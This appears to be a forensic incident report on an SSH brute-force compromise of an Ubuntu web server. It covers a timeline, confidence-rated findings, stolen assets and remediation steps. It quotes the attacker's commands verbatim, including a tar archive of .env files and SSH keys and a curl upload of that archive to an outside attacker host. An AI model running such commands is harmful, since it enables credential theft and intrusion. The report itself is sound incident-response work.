All claims accepted. Here is the full incident report.

---

## Incident Report — web01 Compromise

### Executive Summary

Ubuntu web server `web01` was compromised on **April 13 at 02:13 UTC** via SSH password brute-force against the `deploy` service account. The attacker exfiltrated application secrets, database configuration, and SSH keys, then attempted to pivot to an internal host. No persistence was established — this was a smash-and-grab intrusion.

---

### Attack Timeline

| Time (Apr 13) | Event |
|---|---|
| 02:11:00 | Automated brute-force begins: 46 password attempts against `deploy` from `198.51.100.147`, one every 3 seconds |
| 02:13:15 | Last failed attempt |
| 02:13:22 | **Successful password login** as `deploy` (auth.log line 271) |
| Post-login | Recon: `id`, `uname -a`, `cat /etc/passwd` |
| Post-login | Read `/var/www/shop/.env` (Laravel app secrets) |
| Post-login | Staged exfil archive: `tar czf /tmp/.c.tgz /var/www/shop/.env /var/www/shop/config /home/deploy/.ssh` |
| Post-login | Exfiltrated: `curl -s -T /tmp/.c.tgz http://198.51.100.147:8000/u` |
| Post-login | Cleaned up: `rm -f /tmp/.c.tgz` |
| Post-login | Lateral movement attempt: `ssh deploy@10.20.0.31` using stolen ed25519 key |

---

### Findings

#### 1. Initial Access — SSH Brute-Force (CONFIRMED)
IP `198.51.100.147` ran an automated SSH password attack exclusively targeting the `deploy` account (46 attempts, lines 225–270). The 3-second interval and consistent targeting of a single known username indicate a focused, tooled attack — not opportunistic scanning. The attack succeeded at 02:13:22, the **only password-based login in the entire log** (all 31 other successful logins used publickey from internal 10.20.0.0/24 IPs).

**Confidence: CONFIRMED** — verified against raw auth.log.

#### 2. Data Exfiltration (CONFIRMED)
The attacker archived and uploaded three sensitive targets to their own server:
- **`/var/www/shop/.env`** — Laravel environment file (database credentials, API keys, app secrets)
- **`/var/www/shop/config`** — application configuration directory
- **`/home/deploy/.ssh`** — the deploy account's SSH keys (enables pivoting to any host that trusts this key)

The archive was uploaded via HTTP PUT to `http://198.51.100.147:8000/u` and then deleted.

**Confidence: CONFIRMED** — commands recorded verbatim in deploy's bash_history (lines 19–21).

#### 3. Lateral Movement Attempt (INFERENCE)
The attacker SSHed to internal host `10.20.0.31` as `deploy` using the stolen ed25519 private key, running `hostname; id` — a classic attacker fingerprinting command. The `-o StrictHostKeyChecking=no` flag bypasses host-key verification, consistent with an attacker operating on an unfamiliar network.

**Confidence: INFERENCE** — command is in bash_history (line 23) but whether it succeeded can only be verified from 10.20.0.31's logs.

#### 4. No Persistence Established (CONFIRMED)
No cron jobs, systemd units, SSH authorized_keys entries, backdoor accounts, or shell init modifications were found. The attacker's objective was data theft, not long-term access.

**Confidence: CONFIRMED** — persistence scan clean across all categories; no account-creation events in auth.log.

#### 5. Background Scanning (INFERENCE)
15 other external IPs made single failed login attempts against common usernames (oracle, admin, test, user, ubuntu). This is routine internet noise, unrelated to the targeted attack.

**Confidence: INFERENCE** — pattern consistent with scanning but no threat intelligence hits on these IPs.

---

### What Was Taken

| Asset | Risk |
|---|---|
| `/var/www/shop/.env` | Database passwords, API keys, encryption keys — **treat all application secrets as compromised** |
| `/var/www/shop/config/` | Application configuration — may contain additional secrets or internal service endpoints |
| `/home/deploy/.ssh/` | SSH private keys — **attacker can authenticate as deploy to any host trusting these keys** |

---

### Recommended Immediate Actions

1. **Rotate all secrets** in the shop `.env` file (database passwords, API keys, APP_KEY)
2. **Revoke and regenerate** deploy's SSH keypair; remove the old public key from all authorized_keys files across the fleet
3. **Disable password authentication** for SSH (enforce publickey-only in sshd_config)
4. **Investigate 10.20.0.31** — check its auth.log for a successful login from web01's IP as deploy
5. **Reset the deploy account password** to a strong random value (or disable password entirely)
6. **Implement fail2ban** or equivalent to block brute-force attempts
7. **Audit all hosts** that accepted deploy's ed25519 public key for signs of compromise